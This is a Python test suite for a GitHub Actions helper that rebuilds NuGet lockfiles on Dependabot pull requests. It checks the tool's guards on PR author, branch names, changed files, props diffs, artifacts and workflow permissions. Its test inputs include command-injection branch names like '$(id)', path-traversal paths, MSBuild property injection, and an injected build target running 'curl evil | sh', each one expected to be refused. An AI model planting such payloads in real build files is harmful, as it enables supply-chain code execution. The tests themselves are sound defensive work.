# --------------------------------------------------------------------------------------------------------------------
# Copyright (c) 2026 Roberto Oliveira / Tudo em Código.
# Autor: Roberto Oliveira | Criação: 2026-11-24
# Licenciado sob a Licença Apache, Versão 2.0. Consulte LICENSE e NOTICE na raiz.
# --------------------------------------------------------------------------------------------------------------------

"""Testes do dependabot-lockfiles: guardas de qualificação, validação do artefato, commit e política do workflow."""

import copy
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from io import StringIO
from pathlib import Path
from unittest.mock import patch

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "actions" / "dependabot-lockfiles"))
import dependabot_lockfiles as dl  # noqa: E402

REPO = "tudoemcodigo/lib-tec-core"
SHA = "a" * 40
LOCK = json.dumps({"version": 2, "dependencies": {"net10.0": {}}}).encode()

def good_pr() -> dict:
    return {
        "state": "open",
        "user": {"login": "dependabot[bot]", "type": "Bot"},
        "head": {"ref": "dependabot/nuget/nuget-abc123", "sha": SHA, "repo": {"full_name": REPO, "fork": False}},
        "base": {"ref": "main"},
    }


def props_file() -> dict:
    return {"filename": "Directory.Packages.props", "status": "modified"}


def lock_file(path: str = "TEC.Core/packages.lock.json") -> dict:
    return {"filename": path, "status": "modified", "patch": "@@ -1 +1 @@"}


class TestEvaluatePullRequest(unittest.TestCase):
    def verdict(self, mutate=None, base: str = "main") -> str | None:
        pr = good_pr()
        if mutate:
            mutate(pr)
        return dl.evaluate_pull_request(pr, REPO, base)

    def test_dependabot_pr_from_same_repo_qualifies(self) -> None:
        self.assertIsNone(self.verdict())

    def test_repository_comparison_ignores_case(self) -> None:
        self.assertIsNone(dl.evaluate_pull_request(good_pr(), REPO.upper(), "main"))

    def test_other_authors_are_refused(self) -> None:
        for login, kind in (("fulano", "User"), ("dependabot", "User"), ("dependabot[bot]", "User"), ("renovate[bot]", "Bot")):
            with self.subTest(login=login, kind=kind):
                self.assertIsNotNone(self.verdict(lambda pr: pr["user"].update(login=login, type=kind)))

    def test_fork_or_deleted_head_repo_is_refused(self) -> None:
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"]["repo"].update(full_name="atacante/lib-tec-core")))
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"]["repo"].update(fork=True)))
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"].update(repo=None)))
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"]["repo"].pop("fork")))

    def test_branch_must_be_dependabot_nuget_with_plain_name(self) -> None:
        for ref in (
            "dependabot/github_actions/x",
            "feature/dependabot/nuget/x",
            "dependabot/nuget/",
            "dependabot/nuget/../main",
            "dependabot/nuget/a b",
            "dependabot/nuget/a;rm",
            "dependabot/nuget/$(id)",
            "dependabot/nuget/x.lock",
            "dependabot/nuget/x\nmain",
            "main",
            None,
        ):
            with self.subTest(ref=ref):
                self.assertIsNotNone(self.verdict(lambda pr: pr["head"].update(ref=ref)))

    def test_nested_branch_name_is_accepted(self) -> None:
        self.assertIsNone(self.verdict(lambda pr: pr["head"].update(ref="dependabot/nuget/TEC.Core/Foo-1.2.3")))

    def test_closed_pr_wrong_base_and_bad_sha_are_refused(self) -> None:
        self.assertIsNotNone(self.verdict(lambda pr: pr.update(state="closed")))
        self.assertIsNotNone(self.verdict(lambda pr: pr["base"].update(ref="release")))
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"].update(sha="HEAD")))
        self.assertIsNotNone(self.verdict(lambda pr: pr["head"].update(sha=SHA.upper())))

    def test_malformed_payload_is_refused(self) -> None:
        for payload in (None, [], {}, {"user": {}, "head": {}, "base": None}):
            with self.subTest(payload=payload):
                self.assertIsNotNone(dl.evaluate_pull_request(payload, REPO, "main"))


class TestEvaluateFiles(unittest.TestCase):
    def test_props_version_bump_and_lockfiles_qualify(self) -> None:
        self.assertIsNone(dl.evaluate_files([props_file(), lock_file(), lock_file("TEC.Core.Tests/packages.lock.json")]))

    def test_lockfile_only_qualifies(self) -> None:
        self.assertIsNone(dl.evaluate_files([lock_file()]))

    def test_any_other_file_is_refused(self) -> None:
        for name in (
            "TEC.Core/TEC.Core.csproj",
            "Directory.Build.props",
            "nuget.config",
            "global.json",
            ".github/workflows/ci.yml",
            "build/Tec.Build.targets",
            "src/Program.cs",
            "packages.local.lock.json",
            "Directory.Packages.props.bak",
        ):
            with self.subTest(name=name):
                self.assertIsNotNone(dl.evaluate_files([props_file(), {"filename": name, "status": "modified"}]))

    def test_unsafe_paths_are_refused(self) -> None:
        for name in (
            "../packages.lock.json",
            "/etc/packages.lock.json",
            "a/../packages.lock.json",
            "a\\packages.lock.json",
            ".git/packages.lock.json",
            ".github/packages.lock.json",
            "a//packages.lock.json",
            "a b/packages.lock.json",
            "x/y/z/w/v/u/packages.lock.json",
            None,
        ):
            with self.subTest(name=name):
                self.assertIsNotNone(dl.evaluate_files([lock_file(name)]))

    def test_only_modified_status_is_accepted(self) -> None:
        for status in ("added", "removed", "renamed", "copied"):
            with self.subTest(status=status):
                self.assertIsNotNone(dl.evaluate_files([{**lock_file(), "status": status}]))
        self.assertIsNotNone(dl.evaluate_files([{**lock_file(), "previous_filename": "old/packages.lock.json"}]))

    def test_empty_oversized_or_malformed_lists_are_refused(self) -> None:
        self.assertIsNotNone(dl.evaluate_files([]))
        self.assertIsNotNone(dl.evaluate_files(None))
        self.assertIsNotNone(dl.evaluate_files(["x"]))
        self.assertIsNotNone(dl.evaluate_files([lock_file() for _ in range(dl.MAX_FILES + 1)]))


BASE_PROPS = """<Project>
  <PropertyGroup>
    <ManagePackageVersionsCentrally>true</ManagePackageVersionsCentrally>
  </PropertyGroup>
  <ItemGroup>
    <PackageVersion Include="Foo.Bar" Version="1.0.0" />
    <PackageVersion Include="Baz" Version="2.0.0" Condition="'$(TargetFramework)' == 'net10.0'" />
    <PackageVersion Include="Prop" Version="$(PropVersion)" />
  </ItemGroup>
  <ItemGroup Condition="'$(X)' == 'y'">
    <PackageVersion Include="Outro" Version="3.0.0" />
  </ItemGroup>
</Project>
"""


def with_props(old: str = "", new: str = "") -> str:
    """BASE_PROPS com a primeira ocorrência de `old` trocada por `new`."""
    assert old in BASE_PROPS
    return BASE_PROPS.replace(old, new, 1)


class TestPropsChange(unittest.TestCase):
    def verdict(self, head: str, base: str = BASE_PROPS) -> str | None:
        return dl.validate_props_change(base, head)

    ITEM = '    <PackageVersion Include="Foo.Bar" Version="1.0.0" />\n'

    def test_identical_file_is_accepted(self) -> None:
        self.assertIsNone(self.verdict(BASE_PROPS))

    def test_version_bump_of_simple_and_conditioned_lines_is_accepted(self) -> None:
        head = with_props('Version="1.0.0"', 'Version="1.0.1"').replace('Version="2.0.0"', 'Version="2.1.0-rc.1"')
        self.assertIsNone(self.verdict(head))

    def test_new_simple_line_inside_existing_itemgroup_is_accepted(self) -> None:
        head = with_props(self.ITEM, self.ITEM + '    <PackageVersion Include="Novo.Pacote" Version="1.2.3-beta.1" />\n')
        self.assertIsNone(self.verdict(head))

    def test_new_simple_line_in_the_conditioned_existing_itemgroup_is_accepted(self) -> None:
        head = with_props('  </ItemGroup>\n</Project>', '    <PackageVersion Include="N" Version="1.0.0" />\n  </ItemGroup>\n</Project>')
        self.assertIsNone(self.verdict(head))

    def test_removal_of_simple_line_is_accepted(self) -> None:
        self.assertIsNone(self.verdict(with_props(self.ITEM, "")))

    def test_crlf_files_are_accepted(self) -> None:
        head = with_props(self.ITEM, self.ITEM + '    <PackageVersion Include="N" Version="1.0.0" />\n')
        self.assertIsNone(self.verdict(head.replace("\n", "\r\n"), BASE_PROPS.replace("\n", "\r\n")))

    def test_new_line_with_condition_is_refused(self) -> None:
        line = '    <PackageVersion Include="N" Version="1.0.0" Condition="true" />\n'
        self.assertIsNotNone(self.verdict(with_props(self.ITEM, self.ITEM + line)))

    def test_new_line_with_extra_attribute_is_refused(self) -> None:
        for line in (
            '    <PackageVersion Include="N" Version="1.0.0" VersionOverride="9" />\n',
            '    <PackageVersion Include="N" Version="1.0.0" PrivateAssets="all" />\n',
            '    <PackageVersion Include="N" Version="1.0.0"><Child /></PackageVersion>\n',
            '    <PackageVersion Include="N" Version="1.0.0" /><!-- c -->\n',
            '    <PackageVersion Version="1.0.0" Include="N" />\n',
        ):
            with self.subTest(line=line):
                self.assertIsNotNone(self.verdict(with_props(self.ITEM, self.ITEM + line)))

    def test_hostile_version_or_id_is_refused(self) -> None:
        for include, version in (
            ("N", "$(Evil)"), ("N", "1.0.0;calc"), ("N", "1 0"), ("N", ""), ("N", "[1.0,2.0)"), ("N", "@(x)"), ("N", "%(x)"),
            ("N", "1.0.0'"), ("N$(x)", "1.0.0"), ("N x", "1.0.0"), ("", "1.0.0"), ("../N", "1.0.0"),
        ):  # fmt: skip
            with self.subTest(include=include, version=version):
                line = f'    <PackageVersion Include="{include}" Version="{version}" />\n'
                self.assertIsNotNone(self.verdict(with_props(self.ITEM, self.ITEM + line)))

    def test_tab_indentation_is_refused(self) -> None:
        line = '\t<PackageVersion Include="N" Version="1.0.0" />\n'
        self.assertIsNotNone(self.verdict(with_props(self.ITEM, self.ITEM + line)))

    def test_new_itemgroup_is_refused(self) -> None:
        group = '  <ItemGroup>\n    <PackageVersion Include="N" Version="1.0.0" />\n  </ItemGroup>\n'
        self.assertIsNotNone(self.verdict(with_props("</Project>", group + "</Project>")))

    def test_simple_line_outside_any_itemgroup_is_refused(self) -> None:
        line = '  <PackageVersion Include="N" Version="1.0.0" />\n'
        self.assertIsNotNone(self.verdict(with_props("</Project>", line + "</Project>")))

    def test_import_target_propertygroup_and_comment_are_refused(self) -> None:
        for extra in (
            '  <Import Project="evil.props" />\n',
            '  <Target Name="X" BeforeTargets="Restore"><Exec Command="curl evil | sh" /></Target>\n',
            "  <PropertyGroup><X>1</X></PropertyGroup>\n",
            "  <!-- nota -->\n",
        ):
            with self.subTest(extra=extra):
                self.assertIsNotNone(self.verdict(with_props("</Project>", extra + "</Project>")))

    def test_target_hidden_in_added_line_with_simple_neighbours_is_refused(self) -> None:
        extra = '    <PackageVersion Include="N" Version="1.0.0" />\n    <Target Name="X" />\n'
        self.assertIsNotNone(self.verdict(with_props(self.ITEM, self.ITEM + extra)))

    def test_change_of_conditioned_line_beyond_version_is_refused(self) -> None:
        old = "Condition=\"'$(TargetFramework)' == 'net10.0'\""
        for new in ('Condition="true"', old + ' VersionOverride="9"', ""):
            with self.subTest(new=new):
                self.assertIsNotNone(self.verdict(with_props(old, new)))

    def test_hostile_version_on_conditioned_line_is_refused(self) -> None:
        for version in ("$(Evil)", "1.0 0", "1.0;x"):
            with self.subTest(version=version):
                self.assertIsNotNone(self.verdict(with_props('Version="2.0.0"', f'Version="{version}"')))

    def test_untouched_property_version_is_not_validated(self) -> None:
        self.assertIsNone(self.verdict(with_props('Version="1.0.0"', 'Version="1.0.1"')))

    def test_changed_include_of_conditioned_line_is_refused(self) -> None:
        self.assertIsNotNone(self.verdict(with_props('Include="Baz"', 'Include="Outro2"')))

    def test_unavailable_content_is_refused(self) -> None:
        self.assertIsNotNone(dl.validate_props_change(None, BASE_PROPS))  # type: ignore[arg-type]
        self.assertIsNotNone(dl.validate_props_change(BASE_PROPS, None))  # type: ignore[arg-type]

    def test_props_paths_lists_only_props(self) -> None:
        files = [props_file(), lock_file(), {"filename": "sub/Directory.Packages.props", "status": "modified"}]
        self.assertEqual(dl.props_paths(files), ["Directory.Packages.props", "sub/Directory.Packages.props"])


class TestCheckProps(unittest.TestCase):
    """_check_props compara o props da base de mesclagem com o do SHA do PR (API simulada)."""

    MERGE_BASE = "b" * 40

    def run_check(self, head_text: str) -> str | None:
        pr = {"base": {"sha": "c" * 40}, "head": {"sha": SHA}}
        texts = {self.MERGE_BASE: BASE_PROPS, SHA: head_text}
        with patch.object(dl, "_gh_lines", return_value=[self.MERGE_BASE]) as lines, patch.object(
            dl, "_gh_raw", side_effect=lambda path, ref, repo: texts[ref]
        ):
            result = dl._check_props(REPO, pr, ["Directory.Packages.props"])
        self.assertIn(f"compare/{'c' * 40}...{SHA}", lines.call_args.args[0][-1])
        return result

    def test_new_simple_line_qualifies_and_hostile_one_does_not(self) -> None:
        item = '    <PackageVersion Include="Foo.Bar" Version="1.0.0" />\n'
        self.assertIsNone(self.run_check(with_props(item, item + '    <PackageVersion Include="N" Version="1.0.0" />\n')))
        self.assertIsNotNone(self.run_check(with_props("</Project>", '  <Import Project="x" />\n</Project>')))

    def test_no_props_file_needs_no_api_call(self) -> None:
        with patch.object(dl, "_gh_lines", side_effect=AssertionError):
            self.assertIsNone(dl._check_props(REPO, {}, []))

    def test_invalid_merge_base_is_refused(self) -> None:
        pr = {"base": {"sha": "c" * 40}, "head": {"sha": SHA}}
        with patch.object(dl, "_gh_lines", return_value=["main"]):
            self.assertIsNotNone(dl._check_props(REPO, pr, ["Directory.Packages.props"]))


class TestValidateLockfile(unittest.TestCase):
    def test_valid_lockfile(self) -> None:
        self.assertIsNone(dl.validate_lockfile("TEC.Core/packages.lock.json", LOCK))

    def test_invalid_lockfiles(self) -> None:
        cases = {
            "name": ("TEC.Core/other.json", LOCK),
            "traversal": ("../packages.lock.json", LOCK),
            "not json": ("a/packages.lock.json", b"{nao-json"),
            "not utf8": ("a/packages.lock.json", b"\xff\xfe"),
            "list": ("a/packages.lock.json", b"[]"),
            "version": ("a/packages.lock.json", json.dumps({"version": 9, "dependencies": {}}).encode()),
            "dependencies": ("a/packages.lock.json", json.dumps({"version": 2, "dependencies": []}).encode()),
            "size": ("a/packages.lock.json", b" " * (dl.MAX_LOCKFILE_BYTES + 1)),
        }
        for name, (rel, data) in cases.items():
            with self.subTest(name=name):
                self.assertIsNotNone(dl.validate_lockfile(rel, data))


class TempDirCase(unittest.TestCase):
    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.base = Path(self.temp.name)
        self.workspace = self.base / "ws"
        self.artifact = self.base / "artifact"
        self.workspace.mkdir()
        self.artifact.mkdir()

    def project(self, name: str = "TEC.Core") -> Path:
        directory = self.workspace / name
        directory.mkdir(parents=True, exist_ok=True)
        (directory / f"{name}.csproj").write_text("<Project />", encoding="utf-8")
        return directory

    def artifact_file(self, rel: str, data: bytes = LOCK) -> Path:
        path = self.artifact / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        return path


class TestStageLockfiles(TempDirCase):
    def test_valid_artifact_is_written(self) -> None:
        self.project("TEC.Core")
        self.project("TEC.Core.Tests")
        self.artifact_file("TEC.Core/packages.lock.json")
        self.artifact_file("TEC.Core.Tests/packages.lock.json")
        written, error = dl.stage_lockfiles(self.artifact, self.workspace)
        self.assertIsNone(error)
        self.assertEqual(sorted(written or []), ["TEC.Core.Tests/packages.lock.json", "TEC.Core/packages.lock.json"])
        self.assertEqual((self.workspace / "TEC.Core" / "packages.lock.json").read_bytes(), LOCK)

    def test_one_invalid_file_writes_nothing(self) -> None:
        self.project("TEC.Core")
        self.project("TEC.Core.Tests")
        self.artifact_file("TEC.Core/packages.lock.json")
        self.artifact_file("TEC.Core.Tests/packages.lock.json", b"{ruim")
        written, error = dl.stage_lockfiles(self.artifact, self.workspace)
        self.assertIsNone(written)
        self.assertIsNotNone(error)
        self.assertFalse((self.workspace / "TEC.Core" / "packages.lock.json").exists())

    def test_extra_file_types_are_refused(self) -> None:
        self.project("TEC.Core")
        self.artifact_file("TEC.Core/packages.lock.json")
        self.artifact_file("TEC.Core/Directory.Build.props", b"<Project/>")
        written, error = dl.stage_lockfiles(self.artifact, self.workspace)
        self.assertIsNone(written)
        self.assertIsNotNone(error)
        self.assertFalse((self.workspace / "TEC.Core" / "Directory.Build.props").exists())

    def test_folder_without_project_or_unknown_folder_is_refused(self) -> None:
        (self.workspace / "docs").mkdir()
        self.artifact_file("docs/packages.lock.json")
        self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])
        shutil.rmtree(self.artifact / "docs")
        self.artifact_file("Inexistente/packages.lock.json")
        self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])

    def test_hidden_destination_is_refused(self) -> None:
        for hidden in (".github", ".git"):
            with self.subTest(hidden=hidden):
                directory = self.workspace / hidden
                directory.mkdir(exist_ok=True)
                (directory / "X.csproj").write_text("<Project />", encoding="utf-8")
                self.artifact_file(f"{hidden}/packages.lock.json")
                self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])
                shutil.rmtree(self.artifact / hidden)

    def test_symlinks_in_artifact_or_workspace_are_refused(self) -> None:
        self.project("TEC.Core")
        outside = self.base / "outside.json"
        outside.write_bytes(LOCK)
        try:
            (self.artifact / "TEC.Core").mkdir()
            (self.artifact / "TEC.Core" / "packages.lock.json").symlink_to(outside)
        except (OSError, NotImplementedError):
            self.skipTest("symlink indisponível neste ambiente")
        self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])

        shutil.rmtree(self.artifact / "TEC.Core")
        self.artifact_file("TEC.Core/packages.lock.json")
        target = self.workspace / "TEC.Core" / "packages.lock.json"
        target.symlink_to(outside)
        self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])
        self.assertEqual(outside.read_bytes(), LOCK)

    def test_workspace_folder_symlink_escape_is_refused(self) -> None:
        outside = self.base / "fora"
        outside.mkdir()
        (outside / "Fora.csproj").write_text("<Project />", encoding="utf-8")
        try:
            (self.workspace / "Link").symlink_to(outside, target_is_directory=True)
        except (OSError, NotImplementedError):
            self.skipTest("symlink indisponível neste ambiente")
        self.artifact_file("Link/packages.lock.json")
        self.assertIsNotNone(dl.stage_lockfiles(self.artifact, self.workspace)[1])
        self.assertFalse((outside / "packages.lock.json").exists())


class TestFindLockfiles(TempDirCase):
    def test_prunes_build_dirs_and_finds_nested(self) -> None:
        for rel in ("TEC.Core/packages.lock.json", "obj/packages.lock.json", "TEC.Core/obj/packages.lock.json", "node_modules/x/packages.lock.json"):
            path = self.workspace / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(LOCK)
        (self.workspace / "TEC.Core" / "packages.local.lock.json").write_bytes(LOCK)
        found = [p.as_posix() for p in dl.find_lockfiles(self.workspace)]
        self.assertEqual(found, ["TEC.Core/packages.lock.json"])


@unittest.skipUnless(shutil.which("git"), "git indisponível")
class TestApplyCommand(TempDirCase):
    """cmd_aplicar contra um remoto bare local: commit só dos lockfiles, push sem force."""

    BRANCH = "dependabot/nuget/nuget-abc"

    def git(self, *args: str, cwd: Path | None = None) -> str:
        env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
        return subprocess.run(["git", *args], cwd=cwd or self.workspace, check=True, capture_output=True, text=True, env=env).stdout

    def setUp(self) -> None:
        super().setUp()
        self.remote = self.base / "remote.git"
        self.git("init", "--bare", "-b", "main", str(self.remote), cwd=self.base)
        self.git("init", "-b", self.BRANCH)
        self.git("remote", "add", "origin", str(self.remote))
        self.project("TEC.Core")
        (self.workspace / "TEC.Core" / "packages.lock.json").write_bytes(LOCK)
        self.git("add", "-A")
        self.git("commit", "-m", "base")
        self.git("push", "origin", f"HEAD:refs/heads/{self.BRANCH}")
        self.out = self.base / "github_output"
        self.summary = self.base / "summary"
        env = {
            "LOCKFILES_IN": str(self.artifact),
            "HEAD_REF": self.BRANCH,
            "GH_TOKEN": "DUMMY_KEY_FOR_TESTS",
            "GITHUB_OUTPUT": str(self.out),
            "GITHUB_STEP_SUMMARY": str(self.summary),
            "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t",
        }  # fmt: skip
        patcher = patch.dict(os.environ, env)
        patcher.start()
        self.addCleanup(patcher.stop)
        cwd = os.getcwd()
        os.chdir(self.workspace)
        self.addCleanup(os.chdir, cwd)

    def run_apply(self) -> tuple[int, str]:
        buffer = StringIO()
        with redirect_stdout(buffer):
            rc = dl.cmd_aplicar()
        return rc, buffer.getvalue()

    def remote_files_changed(self) -> list[str]:
        out = self.git("diff", "--name-only", f"{self.BRANCH}~1", self.BRANCH, cwd=self.remote)
        return out.split()

    def test_changed_lockfile_is_committed_and_pushed(self) -> None:
        new = json.dumps({"version": 2, "dependencies": {"net10.0": {"X": {}}}}).encode()
        self.artifact_file("TEC.Core/packages.lock.json", new)
        rc, _ = self.run_apply()
        self.assertEqual(rc, 0)
        self.assertEqual(self.remote_files_changed(), ["TEC.Core/packages.lock.json"])
        self.assertIn("[dependabot skip]", self.git("log", "-1", "--format=%B", self.BRANCH, cwd=self.remote))
        self.assertIn("enviado=true", self.out.read_text(encoding="utf-8"))

    def test_unchanged_lockfile_creates_no_commit(self) -> None:
        self.artifact_file("TEC.Core/packages.lock.json", LOCK)
        before = self.git("rev-parse", self.BRANCH, cwd=self.remote)
        rc, _ = self.run_apply()
        self.assertEqual(rc, 0)
        self.assertEqual(self.git("rev-parse", self.BRANCH, cwd=self.remote), before)
        self.assertIn("enviado=false", self.out.read_text(encoding="utf-8"))

    def test_preexisting_staged_file_aborts_without_pushing(self) -> None:
        (self.workspace / "evil.txt").write_text("x", encoding="utf-8")
        self.git("add", "evil.txt")
        self.artifact_file("TEC.Core/packages.lock.json", json.dumps({"version": 2, "dependencies": {"a": {}}}).encode())
        before = self.git("rev-parse", self.BRANCH, cwd=self.remote)
        rc, output = self.run_apply()
        self.assertEqual(rc, 1)
        self.assertIn("::error::", output)
        self.assertEqual(self.git("rev-parse", self.BRANCH, cwd=self.remote), before)

    def test_invalid_artifact_aborts_without_pushing(self) -> None:
        self.artifact_file("TEC.Core/packages.lock.json", b"{ruim")
        before = self.git("rev-parse", self.BRANCH, cwd=self.remote)
        rc, _ = self.run_apply()
        self.assertEqual(rc, 1)
        self.assertEqual(self.git("rev-parse", self.BRANCH, cwd=self.remote), before)

    def test_branch_moved_by_dependabot_rejects_push_without_force(self) -> None:
        other = self.base / "outro"
        self.git("clone", "-b", self.BRANCH, str(self.remote), str(other), cwd=self.base)
        (other / "novo.txt").write_text("dependabot rebase", encoding="utf-8")
        self.git("add", "-A", cwd=other)
        self.git("commit", "-m", "rebase do dependabot", cwd=other)
        self.git("push", "origin", f"HEAD:refs/heads/{self.BRANCH}", cwd=other)
        moved = self.git("rev-parse", self.BRANCH, cwd=self.remote)
        self.artifact_file("TEC.Core/packages.lock.json", json.dumps({"version": 2, "dependencies": {"b": {}}}).encode())
        rc, output = self.run_apply()
        self.assertEqual(rc, 1)
        self.assertIn("::error::", output)
        self.assertEqual(self.git("rev-parse", self.BRANCH, cwd=self.remote), moved)

    def test_invalid_branch_or_missing_token_is_refused(self) -> None:
        for key, value in (("HEAD_REF", "main"), ("HEAD_REF", "dependabot/nuget/x;id"), ("GH_TOKEN", "")):
            with self.subTest(key=key, value=value), patch.dict(os.environ, {key: value}):
                self.assertEqual(self.run_apply()[0], 2)


class TestWorkflowPolicy(unittest.TestCase):
    """Política estática do workflow e da action: o que a revisão de segurança exige que continue verdadeiro."""

    WORKFLOW = (ROOT / ".github" / "workflows" / "dependabot-lockfiles.yml").read_text(encoding="utf-8")
    CALLER = (ROOT / "template" / ".github" / "workflows" / "dependabot-lockfiles.yml").read_text(encoding="utf-8")
    ACTION = (ROOT / "actions" / "dependabot-lockfiles" / "action.yml").read_text(encoding="utf-8")

    @staticmethod
    def run_blocks(text: str) -> list[str]:
        blocks, lines, i = [], text.splitlines(), 0
        while i < len(lines):
            match = re.match(r"^(\s*)(?:- )?run:\s*(.*)$", lines[i])
            if match:
                indent, rest = len(match.group(1)), match.group(2)
                body = [rest] if rest and rest not in ("|", ">", "|-", ">-") else []
                i += 1
                while i < len(lines) and (not lines[i].strip() or len(lines[i]) - len(lines[i].lstrip()) > indent):
                    body.append(lines[i])
                    i += 1
                blocks.append("\n".join(body))
                continue
            i += 1
        return blocks

    def test_no_expression_is_interpolated_in_run_blocks(self) -> None:
        for text in (self.WORKFLOW, self.ACTION):
            blocks = self.run_blocks(text)
            self.assertTrue(blocks)
            for block in blocks:
                self.assertNotIn("${{", block)

    def test_third_party_actions_are_pinned_by_sha(self) -> None:
        for text in (self.WORKFLOW, self.CALLER, self.ACTION):
            for ref in re.findall(r"uses:\s*(\S+)", text):
                if ref.startswith("tudoemcodigo/"):
                    self.assertTrue(ref.endswith("@v1"), ref)
                else:
                    self.assertRegex(ref, r"@[0-9a-f]{40}$")

    def test_checkouts_never_persist_credentials_and_nothing_uses_cache(self) -> None:
        self.assertEqual(self.WORKFLOW.count("actions/checkout@"), self.WORKFLOW.count("persist-credentials: false"))
        self.assertNotIn("cache:", self.WORKFLOW)

    def test_only_the_publish_job_has_write_permissions(self) -> None:
        jobs = re.split(r"^  (?=[a-z]+:\n)", self.WORKFLOW.split("\njobs:\n", 1)[1], flags=re.M)
        by_name = {block.split(":", 1)[0]: block for block in jobs if block.strip()}
        self.assertEqual(set(by_name), {"avaliar", "restaurar", "publicar"})
        for name in ("avaliar", "restaurar"):
            self.assertNotRegex(by_name[name], r":\s*write\b")
        self.assertIn("contents: write", by_name["publicar"])
        # O job que executa o restore (código do PR) nunca recebe o token de escrita
        self.assertNotIn("github.token", by_name["restaurar"].replace("NUGET_TOKEN: ${{ github.token }}", ""))

    def test_caller_guards_trigger_and_permissions(self) -> None:
        self.assertIn("pull_request_target:", self.CALLER)
        for guard in ("user.login == 'dependabot[bot]'", "head.repo.full_name == github.repository", "dependabot/nuget/"):
            self.assertIn(guard, self.CALLER)
        self.assertNotIn("actions/checkout", self.CALLER)

    def test_template_caller_is_identical_to_what_components_receive(self) -> None:
        # ARQUIVO CANÔNICO: o caller não pode ter nada específico de componente (nome de solução, etc.)
        self.assertNotRegex(self.CALLER, r"\.slnx?\b")


if __name__ == "__main__":
    unittest.main()
